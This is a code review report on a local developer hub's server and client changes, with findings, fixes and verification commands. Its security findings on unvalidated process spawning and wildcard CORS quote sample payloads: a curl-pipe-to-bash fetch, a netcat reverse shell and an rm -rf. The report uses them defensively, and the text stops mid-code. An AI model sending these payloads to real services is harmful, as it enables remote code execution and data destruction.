# Antigravity Conversations Hub: Senior Staff Code Review

**Branch:** `main`  
**Base Commit:** `ef3aeb8ba738388896f8214b712d37a12ace2412` (`origin/main`)  
**Scope of Review:** All uncommitted and untracked changes across client and server (79 files: 40 tracked modified/deleted files, 39 newly added files; ~11,000 LOC changed)  
**Review Type:** Evidence-based architectural, security, performance, correctness, and accessibility code review (Reviewing only; zero source files modified)  
**Report Output:** `docs/code-review/REVIEW_main.md`

---

## 1. Executive Summary

A comprehensive architectural and code-level audit was conducted across all working tree modifications and untracked additions comparing the active working state against `origin/main`.

The reviewed changes represent a substantial feature expansion for Antigravity Conversations Hub:

- **Backend enhancements:** Dynamic skill discovery, parsing, and execution (`skillController.js`, `skillService.js`); host diagnostics, system configuration, and storage breakdown/cleanup (`systemController.js`, `systemService.js`); host filesystem navigation and terminal spawning (`operationsController.js`, `operationsService.js`); and extended conversation search filters (nesting, search term queries, status filtering for active/completed).
- **Frontend modernizations:** Compound layout system (`PageLayout.jsx`), global keyboard-driven search modal (`SearchModal.jsx`), full client-side settings persistence (`useSettings.js`), interactive storage maintenance tabs (`StorageMaintenanceTab.jsx`, `StorageBreakdownTab.jsx`), fine-grained transcript exchanges (`ExchangeCard.jsx`, `CallChip.jsx`, `ThoughtLine.jsx`), and lazy-loaded route architecture.

### Baseline Command Execution Results

1. **Linting (`npm run lint`):**
   - Command: `eslint .`
   - Result: **Passed** with 0 errors and 0 warnings.
   - _Critical Caveat:_ `eslint.config.js` only targets `client/**/*.{js,jsx}` and `server/**/*.js`. As a result, `client/src/components/ui/typewriter-effect.tsx` was completely ignored by ESLint. Furthermore, `eslint-plugin-react` and `eslint-plugin-react-hooks` are missing from the ESLint configuration, allowing missing hook dependency arrays, stale closures, and invalid JSX patterns to pass CI silently.
2. **Server Tests (`npm test`):**
   - Command: `vitest run` in `server`
   - Result: **Passed**. 30 test files passed, 303 individual tests passed (duration 10.33s).
   - _Test Log Observation:_ Test stderr captured `[projectService] Failed to read projects.json at "/tmp/agy-contract-test-...": EISDIR: illegal operation on a directory, read` during search tests, confirming a latent file descriptor bug in `searchService.js`.
3. **Client Build (`npm run build`):**
   - Command: `vite build` in `client`
   - Result: **Passed** in 16.52s.
   - _Warning Emitted:_ Several generated chunks exceed Vite's recommended 500 kB limit:
     - `dist/assets/index-DrwqP5xd.js`: **703.86 kB** (gzip: 228.39 kB)
     - `dist/assets/SettingsPage-BR7MGMQ7.js`: **397.23 kB** (gzip: 117.09 kB)
     - `dist/assets/SleekMarkdownReader-JyUmcgP5.js`: **232.53 kB** (gzip: 72.09 kB)
4. **Client Automated Tests:**
   - Command: `npm --prefix client test`
   - Result: **Failed** (`npm error Missing script: "test"`). Exactly 0 client-side automated tests exist in the repository.

### Issue Counts by Severity

| Severity     | Count  | Primary Impact Areas                                                                                                                                                                                                                                                                                                       |
| ------------ | :----: | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **Critical** |   5    | Remote Code Execution via HTTP, Cross-Origin Process Launching, Server Runtime `EISDIR` Crash, Cache-Busting QueryClient Invalidation                                                                                                                                                                                      |
| **High**     |   11   | Symlink Traversal (LFI), User Workspace Partition Lockout, Intra-Tab Settings Desynchronization, Severe CLS on Route Changes, Dual Animation Bundle Bloat, Virtualizer Measurement Collisions, Inaccessible Cards & Modals, Broken Copy Operations, Missing Frontend Test Suite                                            |
| **Medium**   |   12   | Silent VACUUM Failure, Mock Spawner Bypass, Premature Error Success Reporting, Unassociated Switch Labels, CountUp Division by Zero, Recharts 3 Click Bug, Markdown Heading Anchor Mangling, React 19 Ref Overwrites, Unsanitized Settings JSON Import, Masked Query Errors, Linter Blind Spots, Dead Landing Page Setting |
| **Low**      |   7    | `/api` Prefix Guard Bug, Incomplete `String.replace` Placeholders, Non-Atomic Config Writes, Sticky Collapse State, Font Preload Duplication, BootScreen Splash Lock, Radix Dialog Description Warnings                                                                                                                    |
| **Total**    | **35** |                                                                                                                                                                                                                                                                                                                            |

### Top 5 Most Important Fixes to Implement First

1. **Fix RCE Vulnerabilities in Process Spawners (ISS-001 & ISS-002):** Restrict `editor` in `openSkillInEditor` and `terminalCommand` in `launchConversation` to a strict whitelist of binaries, strip arbitrary argument passing over HTTP, and restrict `cors()` in `server/src/app.js` to localhost origins.
2. **Prevent Cache Discard in `AppQueryProvider` (ISS-005):** Remove `settings?.refetchOnWindowFocus` from `App.jsx`'s `useMemo` dependency array for `QueryClient` and use `client.setDefaultOptions()` inside a `useEffect`.
3. **Fix Server Search `EISDIR` Crash (ISS-004):** In `server/src/services/searchService.js`, pass `paths.projectsJson` (via `getAntigravityPaths(rootDir)`) instead of passing the directory `rootDir` to `loadProjectsJson`.
4. **Unify `useSettings` with `useSyncExternalStore` (ISS-008):** Replace isolated per-component `useState` with a shared external store so settings changes in `SettingsPage` immediately synchronize across all mounted components in the current tab.
5. **Relocate Root `<React.Suspense>` into `<AppLayout>` (ISS-009):** Move the suspense boundary from wrapping `<Routes>` to wrapping `<Outlet />` inside `AppLayout.jsx`, eliminating violent layout flashes and sidebar unmounting during page transitions.

---

## 2. Findings Index

| ID          | Severity |    Category    | File:lines                                                                                                   | One-Line Title                                                                         | Effort |
| ----------- | :------: | :------------: | ------------------------------------------------------------------------------------------------------------ | -------------------------------------------------------------------------------------- | :----: |
| **ISS-001** | Critical |    Security    | `server/src/controllers/skillController.js:116-135`, `server/src/services/skillService.js:407-420`           | Arbitrary process execution via unvalidated `editor` parameter                         |   S    |
| **ISS-002** | Critical |    Security    | `server/src/controllers/operationsController.js:164-172`, `server/src/services/operationsService.js:536-551` | Arbitrary process execution via unvalidated `terminalCommand` parameter                |   S    |
| **ISS-003** | Critical |    Security    | `server/src/app.js:28`                                                                                       | Wildcard CORS enables cross-origin triggering of destructive local endpoints           |   S    |
| **ISS-004** | Critical |  Correctness   | `server/src/services/searchService.js:139, 307`                                                              | `searchService.js` passes directory `rootDir` to `loadProjectsJson`, throwing `EISDIR` |   S    |
| **ISS-005** | Critical |  Performance   | `client/src/App.jsx:21-32`                                                                                   | `QueryClient` re-instantiated on settings change, wiping active query cache            |   S    |
| **ISS-006** |   High   |    Security    | `server/src/services/skillService.js:322-354`, `server/src/services/artifactService.js:108-116`              | Lexical path validation misses symlink traversal check (`fs.realpathSync`)             |   S    |
| **ISS-007** |   High   |  Correctness   | `server/src/services/operationsService.js:671-682`                                                           | `validateDirectoryAccess` hardcodes allowed paths, locking out external drives         |   S    |
| **ISS-008** |   High   |  React State   | `client/src/hooks/useSettings.js:85-130`                                                                     | `useSettings` fails to synchronize settings across components in the same tab          |   M    |
| **ISS-009** |   High   |    React UI    | `client/src/App.jsx:42-57`                                                                                   | Root `<Suspense>` unmounts `<AppLayout>` and `<Sidebar>` on lazy route changes         |   S    |
| **ISS-010** |   High   |  Performance   | `client/package.json:25,27`, `client/src/components/ui/typewriter-effect.tsx:4`                              | Dual animation engines (`framer-motion` + `motion`) bloat bundle by >180 kB            |   S    |
| **ISS-011** |   High   |  Performance   | `server/src/services/systemService.js:271-293, 355-479`                                                      | Synchronous recursive file traversal in `getStorageBreakdown` blocks event loop        |   M    |
| **ISS-012** |   High   |  Performance   | `client/src/pages/TranscriptPage.jsx:202-208, 602-634`                                                       | TanStack Virtual `scrollMargin` miscalculated from unmounted ref; missing item keys    |   M    |
| **ISS-013** |   High   |  Correctness   | `client/src/components/modals/SearchModal.jsx:54-78, 159-211`                                                | Debounce race condition without `AbortController`; missing keyboard navigation         |   M    |
| **ISS-014** |   High   | Accessibility  | `client/src/components/ui/EntityCard.jsx:9-31`, `ConversationCard.jsx:40-46`                                 | Interactive cards lack `role="button"`, `tabIndex={0}`, and Enter/Space handlers       |   S    |
| **ISS-015** |   High   |  Correctness   | `client/src/pages/ConversationsPage.jsx:135-138`, `client/src/pages/SkillsPage.jsx:144-151`                  | Invalid CLI resume command copied; SkillsPage copy toasts without clipboard writes     |   S    |
| **ISS-016** |   High   |    Testing     | `client/package.json`                                                                                        | Total absence of frontend automated test infrastructure                                |   L    |
| **ISS-017** |  Medium  |  Correctness   | `server/src/controllers/systemController.js:158-163`, `server/src/services/systemService.js:604-633`         | VACUUM silently fails on readonly DB connection, claiming 0 B reclaimed                |   S    |
| **ISS-018** |  Medium  |    Testing     | `server/src/controllers/operationsController.js:167-171, 277-279, 326-328`                                   | Controller fails to forward `spawnFn`, launching real host processes in tests          |   S    |
| **ISS-019** |  Medium  |  Correctness   | `server/src/services/skillService.js:440-447, 503-510`                                                       | `openSkillInEditor` and `revealSkillInFolder` return `success: true` on exceptions     |   S    |
| **ISS-020** |  Medium  | Accessibility  | `client/src/components/settings/SettingsPrimitives.jsx:82-109`, Settings Tabs                                | Settings switches lack programmatic `<label htmlFor>` and `aria-label` links           |   M    |
| **ISS-021** |  Medium  |  Correctness   | `client/src/components/ui/CountUp.jsx:18-47`                                                                 | Division by zero on `duration <= 0` generates `NaN`; missing dependency in effect      |   S    |
| **ISS-022** |  Medium  |  Correctness   | `client/src/components/settings/StorageBreakdownTab.jsx:267`                                                 | Recharts 3 Donut slice click event payload misread (`entry.id` undefined)              |   S    |
| **ISS-023** |  Medium  |  Correctness   | `client/src/components/artifacts/SleekMarkdownReader.jsx:151-163`, `ExchangeCard.jsx:33-62`                  | Heading IDs evaluate to `[object Object]`; links lack protocol sanitization            |   S    |
| **ISS-024** |  Medium  | React Specific | `client/src/components/ui/CardSpotlight.jsx:26-34`                                                           | Props spread clobbers internal ref and mouse handler; unthrottled mousemove            |   S    |
| **ISS-025** |  Medium  |    Security    | `client/src/hooks/useSettings.js:22-35, 63-80`                                                               | Unsanitized settings JSON import allows prototype pollution and malformed types        |   S    |
| **ISS-026** |  Medium  | Error Handling | `client/src/pages/ConversationsPage.jsx:106-116`, `HomePage.jsx:50-65`                                       | React Query destructuring ignores errors, showing empty state on network fault         |   M    |
| **ISS-027** |  Medium  |   Clean Code   | `eslint.config.js`                                                                                           | ESLint ignores `.tsx` files and lacks `eslint-plugin-react-hooks`                      |   S    |
| **ISS-028** |  Medium  |   Clean Code   | `client/src/App.jsx:45-54`, `client/src/hooks/useSettings.js`                                                | Settings `defaultLandingPage` is completely ignored by router configuration            |   S    |
| **ISS-029** |   Low    |  Correctness   | `server/src/app.js:47-54`                                                                                    | Express route `/api/*` misses root `/api`, serving React HTML document                 |   S    |
| **ISS-030** |   Low    |  Correctness   | `server/src/services/operationsService.js:513-516`                                                           | `String.replace('{id}')` replaces only first placeholder occurrence                    |   S    |
| **ISS-031** |   Low    |   Resilience   | `server/src/services/systemService.js:101-103`                                                               | Non-atomic write in `updateSystemConfig` risks config corruption on process crash      |   S    |
| **ISS-032** |   Low    |  Correctness   | `client/src/components/ui/ModernCodeBlock.jsx:48-54`                                                         | Collapse state never resets when code content changes from long to short               |   S    |
| **ISS-033** |   Low    |  Performance   | `client/index.html:36-37`, `client/src/index.css:4-34`                                                       | Font preload mismatch downloads Product Sans twice; duplicate fonts on disk            |   S    |
| **ISS-034** |   Low    |       UX       | `client/src/components/layout/BootScreen.jsx:6-47`                                                           | Mandatory 3s splash screen on every refresh; ignores `animationsEnabled`               |   S    |
| **ISS-035** |   Low    | Accessibility  | `client/src/components/modals/SearchModal.jsx:87-89`, `ArtifactPreviewModal.jsx:11-17`                       | Missing accessible description in Radix Dialog containers                              |   S    |

---

## 3. Detailed Findings, Grouped by File

### File: `server/src/controllers/skillController.js` & `server/src/services/skillService.js`

#### ISS-001

- **Severity / Category / Effort:** Critical / B. Security / S
- **Location:** `server/src/controllers/skillController.js:116-135`, `server/src/services/skillService.js:407-420`
- **Problem:** `req.body.editor` is passed directly to `openSkillInEditorService(skillPath, options)`, which splits `options.editor` on whitespace and executes `spawnFn(editorBin, editorArgs)`. Because `cors()` is enabled for all origins, an attacker hosting a malicious webpage can trigger arbitrary process execution on the developer's machine by issuing a cross-origin POST request to `http://localhost:3001/api/skills/open-editor` with `{ path: "...", editor: "curl -s evil.sh | bash" }` or `{ editor: "bash -c malicious" }`.
- **Why it matters:** From first principles, a local developer daemon binding an HTTP port must never allow arbitrary executable execution without strict authentication or strict allowlisting. Passing raw string input to `child_process.spawn` with whitespace tokenization enables Remote Code Execution (RCE).
- **Current code:**

```javascript
// server/src/controllers/skillController.js:116-132
const skillPath = req.body?.path;
const editor = req.body?.editor;

const options = {
  editor,
  rootDir: req.app.locals.rootDir,
  spawnFn: req.app.locals.spawnFn,
};
const result = openSkillInEditorService(skillPath, options);

// server/src/services/skillService.js:411-417
const editorCommand = options.editor || "code";
const parts = editorCommand.trim().split(/\s+/);
const editorBin = parts[0];
const editorArgs = [...parts.slice(1), resolved];

const child = spawnFn(editorBin, editorArgs, {
  detached: true,
  stdio: "ignore",
});
```

- **Recommended fix:**
  Validate `options.editor` against a strict allowlist of recognized editor binaries, and reject any flags, paths, or shell metacharacters:

```javascript
// server/src/services/skillService.js
const ALLOWED_EDITORS = new Set([
  "code",
  "code-insiders",
  "cursor",
  "subl",
  "atom",
  "webstorm",
  "idea",
  "vim",
  "nvim",
  "nano",
  "gedit",
  "notepad",
]);

export function openSkillInEditor(skillPath, options = {}) {
  const resolved = validateSafeSkillPath(skillPath, options);
  const spawnFn = options.spawnFn || spawn;

  let editorBin = "code";
  if (options.editor && typeof options.editor === "string") {
    const requested = path.basename(options.editor.trim().toLowerCase());
    if (ALLOWED_EDITORS.has(requested)) {
      editorBin = requested;
    } else {
      const error = new Error(
        `Unsupported or forbidden editor: "${options.editor}". Allowed: ${Array.from(ALLOWED_EDITORS).join(", ")}`,
      );
      error.status = 400;
      error.code = "INVALID_EDITOR";
      throw error;
    }
  }

  const editorArgs = [resolved];
  try {
    const child = spawnFn(editorBin, editorArgs, {
      detached: true,
      stdio: "ignore",
    });
    if (child && typeof child.unref === "function") {
      child.unref();
    }
    return {
      success: true,
      path: resolved,
      editor: editorBin,
      spawned: true,
    };
  } catch (err) {
    return {
      success: false,
      path: resolved,
      editor: editorBin,
      spawned: false,
      message: err.message,
    };
  }
}
```

- **Why this fix is the best option:** Allowlisting restricts execution strictly to code editors and prevents arbitrary binary arguments from being injected into the shell. Regex filtering was rejected because filtering metacharacters still permits running dangerous binaries like `curl`, `bash`, `python`, or `rm`.
- **Risk of the change:** Low. Request bodies specifying non-editor binaries will return HTTP 400.
- **Verification:** Run `curl -X POST http://localhost:3001/api/skills/open-editor -H "Content-Type: application/json" -d '{"path":"/valid/path/SKILL.md","editor":"bash"}'` and verify response is HTTP 400 `INVALID_EDITOR`.

---

### File: `server/src/controllers/operationsController.js` & `server/src/services/operationsService.js`

#### ISS-002

- **Severity / Category / Effort:** Critical / B. Security / S
- **Location:** `server/src/controllers/operationsController.js:164-172`, `server/src/services/operationsService.js:536-551`
- **Problem:** `launchConversation` takes `terminalCommand` directly from `req.body` or `req.query` without validation. `launchTerminalSession` splits this string on whitespace and spawns `parts[0]` with `parts.slice(1)`. If `parts.slice(1)` does not end with `--`, it executes whatever command was passed directly without attaching `agy`.
- **Why it matters:** Any HTTP client (or malicious cross-origin script via `cors()`) can invoke `POST /api/conversations/:id/launch` with `{ terminalCommand: "nc -e /bin/sh 10.0.0.1 4444" }` or `{ terminalCommand: "xterm -e rm -rf /" }` and spawn arbitrary processes.
- **Current code:**

```javascript
// server/src/controllers/operationsController.js:164-172
const terminalCommand = req.body?.terminalCommand || req.query?.terminalCommand;
const workspacePath = resolveWorkspacePath(existing.workspace_uris);

const result = launchTerminalSession(id, {
  terminalCommand,
  workspacePath,
  rootDir: req.app.locals.rootDir,
});

// server/src/services/operationsService.js:544-550
if (effectiveTerminalCommand) {
  const parts = effectiveTerminalCommand.trim().split(/\s+/);
  termBin = parts[0];
  termArgs = parts.slice(1);
  if (termArgs.length === 0 || termArgs[termArgs.length - 1] === "--") {
    termArgs.push("agy", "--conversation", conversationId);
  }
}
```

- **Recommended fix:**
  Do not allow ad-hoc untrusted `terminalCommand` overrides via HTTP requests. Rely exclusively on server-side configuration (`hub-config.json`):

```javascript
// server/src/controllers/operationsController.js:164-172
const workspacePath = resolveWorkspacePath(existing.workspace_uris);

const result = launchTerminalSession(id, {
  workspacePath,
  rootDir: req.app.locals.rootDir,
  spawnFn: req.app.locals.spawnFn,
});
```

In `server/src/services/operationsService.js:544-550`, remove `options.terminalCommand` acceptance and read only from `sysConfig.custom_terminal_command`, verifying that `termBin` is an approved terminal emulator.

- **Why this fix is the best option:** Moves execution authority exclusively to local configuration (`hub-config.json`), stripping arbitrary shell arguments from the HTTP request contract.
- **Risk of the change:** Moderate. Ad-hoc terminal overrides in the HTTP request body are ignored.
- **Verification:** Issue `POST /api/conversations/:id/launch` with `{ terminalCommand: "touch /tmp/hacked" }`. Verify `/tmp/hacked` is not created.

---

#### ISS-007

- **Severity / Category / Effort:** High / A. Correctness & Bugs / S
- **Location:** `server/src/services/operationsService.js:671-682`
- **Problem:** `validateDirectoryAccess` hardcodes allowed parent directories to `[os.homedir(), os.tmpdir(), options.rootDir || PATHS.geminiRoot]`.
- **Why it matters:** On Linux and macOS developer machines, project workspaces are frequently stored on secondary partitions, external drives, or mount points (e.g. `/run/media/...`, `/mnt/data/...`, `/Volumes/...`, `/opt/...`). When a user views a project stored on a secondary mount and clicks "Open in File Manager" or "Open in Terminal", `validateDirectoryAccess` throws `403 FORBIDDEN_PATH`, locking users out of their repositories.
- **Current code:**

```javascript
// server/src/services/operationsService.js:671-682
const allowedRoots = [
  os.homedir(),
  os.tmpdir(),
  options.rootDir ? path.resolve(options.rootDir) : PATHS.geminiRoot,
].map((p) => path.resolve(p));

const isAllowed = allowedRoots.some(
  (root) => normalized === root || normalized.startsWith(root + path.sep),
);
if (!isAllowed) {
  const error = new Error(
    `Access denied: path "${dirPath}" is outside allowed boundaries`,
  );
  error.status = 403;
  error.code = "FORBIDDEN_PATH";
  throw error;
}
```

- **Recommended fix:**
  Include registered project workspaces from `projects.json` in the set of allowed roots:

```javascript
// server/src/services/operationsService.js
import { loadProjectsJson } from "./projectService.js";
import { getAntigravityPaths } from "../config/paths.js";

function getAllowedDirectoryRoots(options = {}) {
  const rootDir = options.rootDir;
  const paths = getAntigravityPaths(rootDir);
  const baseRoots = [os.homedir(), os.tmpdir(), paths.geminiRoot];

  try {
    const projectsData = loadProjectsJson(paths.projectsJson);
    if (projectsData && projectsData.projects) {
      for (const p of Object.values(projectsData.projects)) {
        if (p && p.workspace_path && typeof p.workspace_path === "string") {
          baseRoots.push(p.workspace_path);
        }
      }
    }
  } catch {}

  return baseRoots.map((p) => path.resolve(p));
}
```

In `validateDirectoryAccess`:

```javascript
const allowedRoots = getAllowedDirectoryRoots(options);
const isAllowed = allowedRoots.some(
  (root) => normalized === root || normalized.startsWith(root + path.sep),
);
if (!isAllowed) {
  const error = new Error(
    `Access denied: path "${dirPath}" is outside allowed boundaries`,
  );
  error.status = 403;
  error.code = "FORBIDDEN_PATH";
  throw error;
}
```

- **Why this fix is the best option:** Safely grants access to repositories explicitly tracked by Antigravity Hub without opening the entire root filesystem.
- **Risk of the change:** None. Expands access strictly to registered user projects.
- **Verification:** Register a project with path `/run/media/test/repo` in `projects.json`. Call `openSystemDirectory('/run/media/test/repo')` and verify it succeeds without 403.

---

#### ISS-018

- **Severity / Category / Effort:** Medium / I. Testing Gaps & Correctness / S
- **Location:** `server/src/controllers/operationsController.js:167-171, 277-279, 326-328`
- **Problem:** `req.app.locals.spawnFn` is provided in `app.js` for dependency injection. `operationsController.js` never passes `spawnFn` to `openSystemDirectory`, `openDirectoryInTerminal`, or `launchTerminalSession`.
- **Why it matters:** Automated tests invoking `/api/operations/open-directory` or `/api/operations/open-terminal-directory` bypass test mocks and spawn real operating system processes (`xdg-open`, `open`, `Terminal`) on the host running the tests, causing desktop window popups and potential CI test failures.
- **Current code:**

```javascript
// server/src/controllers/operationsController.js:277-279
const rootDir = req.app.locals.rootDir;
const result = openSystemDirectory(dirPath, { rootDir });

// server/src/controllers/operationsController.js:326-328
const rootDir = req.app.locals.rootDir;
const result = openDirectoryInTerminal(dirPath, { rootDir });
```

- **Recommended fix:**
  Pass `spawnFn: req.app.locals.spawnFn` across all controller actions:

```javascript
// server/src/controllers/operationsController.js
export function openDirectoryHandler(req, res, next) {
  try {
    const { path: dirPath } = req.body || {};
    const rootDir = req.app.locals.rootDir;
    const spawnFn = req.app.locals.spawnFn;
    const result = openSystemDirectory(dirPath, { rootDir, spawnFn });
    res.json(result);
  } catch (err) {
    next(err);
  }
}

export function openTerminalDirectoryHandler(req, res, next) {
  try {
    const { path: dirPath } = req.body || {};
    const rootDir = req.app.locals.rootDir;
    const spawnFn = req.app.locals.spawnFn;
    const result = openDirectoryInTerminal(dirPath, { rootDir, spawnFn });
    res.json(result);
  } catch (err) {
    next(err);
  }
}
```

- **Why this fix is the best option:** Standardizes dependency injection across the codebase.
- **Risk of the change:** None in production (defaults to `child_process.spawn`).
- **Verification:** Run `npm test -- tests/storageOperations.test.js` and verify mock spawner captures calls without external desktop windows popping up.

---

### File: `server/src/app.js`

#### ISS-003

- **Severity / Category / Effort:** Critical / B. Security / S
- **Location:** `server/src/app.js:28`
- **Problem:** `app.use(cors())` configures `Access-Control-Allow-Origin: *` without restriction. Antigravity Hub provides destructive and host-mutating endpoints (`DELETE /api/conversations/:id`, `POST /api/system/storage/clean`, `POST /api/conversations/:id/launch`, `POST /api/skills/open-editor`).
- **Why it matters:** A developer browsing the web while Antigravity Hub runs on `localhost:3001` can be victimized by a malicious website issuing cross-origin fetch requests to delete local conversations, wipe the temporary directory via `/api/system/storage/clean`, or launch local processes.
- **Current code:**

```javascript
// server/src/app.js:28
app.use(cors());
app.use(express.json());
```

- **Recommended fix:**
  Restrict CORS strictly to loopback/localhost origins:

```javascript
// server/src/app.js
const ALLOWED_ORIGIN_REGEX = /^http:\/\/(localhost|127\.0\.0\.1)(:[0-9]+)?$/;

app.use(
  cors({
    origin: (origin, callback) => {
      // Allow non-browser agents (curl, tests, CLI) where origin is undefined
      if (!origin || ALLOWED_ORIGIN_REGEX.test(origin)) {
        return callback(null, true);
      }
      callback(
        new Error(
          "Cross-Origin Request Blocked by Antigravity Hub Security Policy",
        ),
      );
    },
    methods: ["GET", "POST", "PUT", "DELETE", "OPTIONS"],
    credentials: true,
  }),
);
```

- **Why this fix is the best option:** Protects against Drive-by Cross-Origin Request Forgery while allowing the local Vite frontend development server (`localhost:3000` / `localhost:5173`) to communicate seamlessly.
- **Risk of the change:** Low. External domains cannot call the API.
- **Verification:** Run `curl -H "Origin: https://malicious.com" -I http://localhost:3001/api/conversations` and verify the request is blocked or lacks CORS approval headers.

---

#### ISS-029

- **Severity / Category / Effort:** Low / A. Correctness & Bugs / S
- **Location:** `server/src/app.js:47-54`
- **Problem:** Route guard `/api/*` requires at least one character following `/api/`. A request to `GET /api` misses this guard and falls through to the SPA catch-all handler (`app.get('*')`), serving the React HTML document instead of a JSON 404.
- **Why it matters:** API clients querying `/api` receive an HTML document with HTTP 200, breaking automated clients and API inspection tools.
- **Current code:**

```javascript
// server/src/app.js:47-54
app.all("/api/*", (req, res) => {
  res.status(404).json({
    error: {
      message: `API endpoint not found: ${req.method} ${req.path}`,
      code: "NOT_FOUND",
    },
  });
});
```

- **Recommended fix:**

```javascript
// server/src/app.js:47-54
app.all(["/api", "/api/*"], (req, res) => {
  res.status(404).json({
    error: {
      message: `API endpoint not found: ${req.method} ${req.path}`,
      code: "NOT_FOUND",
    },
  });
});
```

- **Why this fix is the best option:** Standard Express route array covering both the prefix root and child paths.
- **Risk of the change:** Zero risk.
- **Verification:** `curl -s http://localhost:3001/api | grep "NOT_FOUND"` returns JSON 404.

---

### File: `server/src/services/searchService.js`

#### ISS-004

- **Severity / Category / Effort:** Critical / A. Correctness & Bugs / S
- **Location:** `server/src/services/searchService.js:139, 307`
- **Problem:** `searchConversations` and `searchFallbackLike` pass `rootDir` (a directory path) directly to `loadProjectsJson(rootDir)`. `loadProjectsJson(projectsJsonPath = PATHS.projectsJson)` expects the file path to `projects.json`, not a directory.
- **Why it matters:** When `options.rootDir` is provided (such as in contract tests or customized user environments), `fs.readFileSync(filePath, 'utf8')` inside `loadProjectsMap` attempts to read the directory as a file, throwing `EISDIR: illegal operation on a directory, read`. This triggers error logs to stderr and causes all project name resolutions in search results to fail.
- **Current code:**

```javascript
// server/src/services/searchService.js:139
const projectsJson = loadProjectsJson(rootDir);

// server/src/services/searchService.js:307
const projectsJson = loadProjectsJson(rootDir);
```

- **Recommended fix:**
  Use `getAntigravityPaths(rootDir)` to resolve the proper file path:

```javascript
// server/src/services/searchService.js
import { getAntigravityPaths } from "../config/paths.js";

// In searchFallbackLike (line 139) and searchConversations (line 307):
const paths = getAntigravityPaths(rootDir);
const projectsJson = loadProjectsJson(paths.projectsJson);
```

- **Why this fix is the best option:** Correctly resolves `projects.json` regardless of whether custom `rootDir` is configured.
- **Risk of the change:** Zero risk. Eliminates runtime `EISDIR` errors.
- **Verification:** Run `npm test -- tests/frontendApiContract.test.js` and verify no `EISDIR` errors appear in the test output.

---

### File: `server/src/services/systemService.js` & `server/src/controllers/systemController.js`

#### ISS-011

- **Severity / Category / Effort:** High / C. Performance & Efficiency / M
- **Location:** `server/src/services/systemService.js:271-293, 355-479`, `server/src/controllers/systemController.js:126-139`
- **Problem:** `getStorageBreakdown` traverses 8 complete directory trees synchronously using `fs.readdirSync` and `fs.statSync`. When `?refresh=true` is requested or the 60-second cache expires, the entire traversal runs on the Node.js event loop thread.
- **Why it matters:** Developers with thousands of brain artifacts, large logs, or multiple worktrees experience complete server freezes for 2–5 seconds during storage queries. Inbound HTTP requests, search calls, and health checks are queued and can time out.
- **Current code:**

```javascript
// server/src/services/systemService.js:271-291
function scanDirRecursive(dirPath, itemsList, filterFn = null) {
  if (!fs.existsSync(dirPath)) return;
  try {
    const entries = fs.readdirSync(dirPath, { withFileTypes: true });
    for (const entry of entries) {
      if (entry.name === ".git") continue;
      const fullPath = path.join(dirPath, entry.name);
      try {
        if (entry.isDirectory()) {
          scanDirRecursive(fullPath, itemsList, filterFn);
        } else if (entry.isFile()) {
          const stat = fs.statSync(fullPath);
          itemsList.push({
            name: entry.name,
            path: fullPath,
            bytes: stat.size,
          });
        }
      } catch {}
    }
  } catch {}
}
```

- **Recommended fix:**
  Refactor `scanDirRecursive` to be asynchronous using `fs.promises.readdir` and `fs.promises.stat`, implement a maximum recursion depth cap (`maxDepth = 6`), and rate-limit forced cache refreshes:

```javascript
// server/src/services/systemService.js
async function scanDirRecursiveAsync(
  dirPath,
  itemsList,
  filterFn = null,
  depth = 0,
  maxDepth = 6,
) {
  if (depth > maxDepth) return;
  try {
    const entries = await fs.promises.readdir(dirPath, { withFileTypes: true });
    for (const entry of entries) {
      if (entry.name === ".git") continue;
      const fullPath = path.join(dirPath, entry.name);
      try {
        if (entry.isDirectory()) {
          await scanDirRecursiveAsync(
            fullPath,
            itemsList,
            filterFn,
            depth + 1,
            maxDepth,
          );
        } else if (entry.isFile()) {
          const stat = await fs.promises.stat(fullPath);
          itemsList.push({
            name: entry.name,
            path: fullPath,
            bytes: stat.size,
          });
        }
      } catch {}
    }
  } catch {}
}
```

Make `getStorageBreakdown` an `async` function and await it in `systemController.js`.

- **Why this fix is the best option:** Allows the Node event loop to process other incoming I/O and HTTP requests between directory reads.
- **Risk of the change:** Low. The controller becomes asynchronous.
- **Verification:** Run Apache Bench or autocannon: `npx autocannon -c 10 -d 5 http://localhost:3001/api/system/storage?refresh=true` and verify requests per second remain high without event loop stalls.

---

#### ISS-017

- **Severity / Category / Effort:** Medium / A. Correctness & Bugs / S
- **Location:** `server/src/controllers/systemController.js:158-163`, `server/src/services/systemService.js:604-633`
- **Problem:** `executeStorageCleanup('vacuum')` expects `options.db` to execute `VACUUM;`. In production (`index.js`), `app.locals.db` is never initialized. When `executeStorageCleanup` runs, `db` is undefined, causing the vacuum step to be skipped entirely while returning `reclaimedBytes: 0`. Furthermore, SQLite `VACUUM` requires a writable database connection; if run against a readonly connection, it throws an error that is swallowed by an empty `catch {}`.
- **Why it matters:** The database optimization feature shown in the Settings UI never actually compacts the database in production.
- **Current code:**

```javascript
// server/src/services/systemService.js:604-633
if (target === "vacuum" || target === "all") {
  const db = options.db;
  const summariesPath = paths.cli.summariesDb;
  if (db && typeof db.prepare === "function") {
    try {
      // ...
      db.exec("VACUUM;");
      // ...
    } catch {}
  }
}
```

- **Recommended fix:**
  Import `getWritableDb` and resolve a connection if `options.db` is not supplied:

```javascript
// server/src/services/systemService.js
import { getWritableDb } from "../db/connection.js";

// Inside executeStorageCleanup:
if (target === "vacuum" || target === "all") {
  const summariesPath = paths.cli.summariesDb;
  let db = options.db;
  let ownedConnection = false;

  if (!db || typeof db.exec !== "function") {
    try {
      db = getWritableDb({ rootDir: options.rootDir });
      ownedConnection = true;
    } catch (err) {
      console.warn(
        "[systemService] Could not obtain writable DB for VACUUM:",
        err.message,
      );
    }
  }

  if (db && typeof db.prepare === "function") {
    try {
      if (dryRun) {
        const rowPages = db.prepare("PRAGMA freelist_count;").get();
        const rowSize = db.prepare("PRAGMA page_size;").get();
        const freelistCount = rowPages ? Object.values(rowPages)[0] || 0 : 0;
        const pageSize = rowSize ? Object.values(rowSize)[0] || 4096 : 4096;
        const estFreelist = freelistCount * pageSize;
        if (estFreelist > 0) {
          filesAffected += 1;
          reclaimedBytes += estFreelist;
        }
      } else {
        let sizeBefore = 0;
        if (fs.existsSync(summariesPath)) {
          try {
            sizeBefore = fs.statSync(summariesPath).size;
          } catch {}
        }
        db.exec("VACUUM;");
        let sizeAfter = 0;
        if (fs.existsSync(summariesPath)) {
          try {
            sizeAfter = fs.statSync(summariesPath).size;
          } catch {}
        }
        filesAffected += 1;
